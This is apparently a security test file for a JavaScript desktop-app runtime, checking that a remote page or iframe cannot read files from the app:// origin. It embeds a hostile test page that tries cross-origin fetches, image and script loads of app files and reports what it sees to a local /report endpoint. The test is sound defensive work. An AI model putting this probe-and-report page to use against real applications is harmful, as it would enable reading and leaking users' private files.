// pageOrigin "app" check (#123). See ../../../README.md.
// Prints `page-origin: PASS|FAIL|INFO …` lines to the dev console.
const out = (kind, msg) => console.log(`page-origin: ${kind} ${msg}`);
const check = (ok, msg) => out(ok ? 'PASS' : 'FAIL', msg);
const enc = new TextEncoder();

const dir = tjs.tmpDir + '/tinyjs-page-origin';
const fx = { txt: dir + '/hello.txt', html: dir + '/pwn.html', text: 'hello from disk' };

// A hostile origin: a loopback page that tries to read the app's files.
// It reports what it saw back to this server (it has no tiny).
const evilReports = [];
const evilPage = `<!doctype html><title>evil</title><script>
const rep = (k, v) => fetch('/report?' + new URLSearchParams({ ctx: new URLSearchParams(location.search).get('ctx') || 'window', k, v }));
(async () => {
  try { const r = await fetch('app://localhost/data.json'); rep('cors-fetch', 'READ ' + r.status + ' ' + (await r.text())); }
  catch (e) { rep('cors-fetch', 'blocked: ' + e.message); }
  try { const r = await fetch('app://localhost/data.json', { mode: 'no-cors' }); rep('nocors-fetch', 'type ' + r.type + ' status ' + r.status); }
  catch (e) { rep('nocors-fetch', 'blocked: ' + e.message); }
  const img = new Image();
  img.onload = () => rep('img', 'loaded');
  img.onerror = () => rep('img', 'error');
  img.src = 'app://localhost/__tiny/file' + ${JSON.stringify(fx.txt)};
  const s = document.createElement('script');
  s.onload = () => rep('script', 'loaded');
  s.onerror = () => rep('script', 'error');
  s.src = 'app://localhost/lib/mod.js';
  document.head.appendChild(s);
  rep('media-base', typeof window.__TINY_MEDIA_BASE);
})();
</script>`;
let server = null;
function startEvil() {
  server = tjs.serve({
    port: 0, listenIp: '127.0.0.1',
    fetch(req) {
      const u = new URL(req.url);
      if (u.pathname === '/report') {
        evilReports.push(Object.fromEntries(u.searchParams));
        return new Response('ok');
      }
      return new Response(evilPage, { headers: { 'content-type': 'text/html' } });
    },
  });
  return `http://127.0.0.1:${server.port}/evil.html`;
}

let sub = null;
export const api = {
  async fixtures() {
    await tjs.makeDir(dir, { recursive: true });
    await tjs.writeFile(fx.txt, enc.encode(fx.text));
    await tjs.writeFile(fx.html, enc.encode('<title>pwned</title><script>parent.postMessage("pwned","*")</script>'));
    return fx;
  },
  evilUrl() { return server ? `http://127.0.0.1:${server.port}/evil.html` : startEvil(); },
  subReport(r) { sub = r; return true; },
  async report(results, app) {
    for (const [k, m] of results) out(k, m);
    const subWait = Date.now();
    while (!sub && Date.now() - subWait < 4000) await new Promise((r) => setTimeout(r, 100));
    check(sub?.href === 'app://localhost/sub/page.html', 'win.open sub/page.html loads at ' + sub?.href);
    await new Promise((r) => setTimeout(r, 1500));
    for (const r of evilReports) out('INFO', `hostile ${r.ctx}: ${r.k} -> ${r.v}`);
    const win = evilReports.filter((r) => r.ctx === 'window');
    const frame = evilReports.filter((r) => r.ctx === 'frame');
    const leaked = (rs) => rs.some((r) => r.k === 'cors-fetch' && r.v.startsWith('READ'));
    check(frame.length && !leaked(frame), 'remote iframe cannot read app:// files with fetch');
    check(win.length && !leaked(win), 'remote window cannot read app:// files with fetch');
    check(win.length && win.every((r) => !/loaded|type opaque status 0|type basic/.test(r.v) || r.k === 'nocors-fetch'),
      'remote window loads nothing from app:// (img/script)');
    const base = evilReports.filter((r) => r.k === 'media-base');
    check(base.length === 2 && base.every((r) => r.v === 'undefined'),
      'remote window and iframe are not told the Linux media server (' + base.map((r) => r.ctx + ':' + r.v).join(' ') + ')');
    out('INFO', 'done');
  },
};

export function init(app) {
  (async () => {
    await new Promise((r) => setTimeout(r, 1500));
    app.win.open('sub', { page: 'sub/page.html', title: 'sub', size: '300x200' });
    app.win.open('evil', { page: api.evilUrl(), title: 'evil', size: '300x200' });
  })();
}
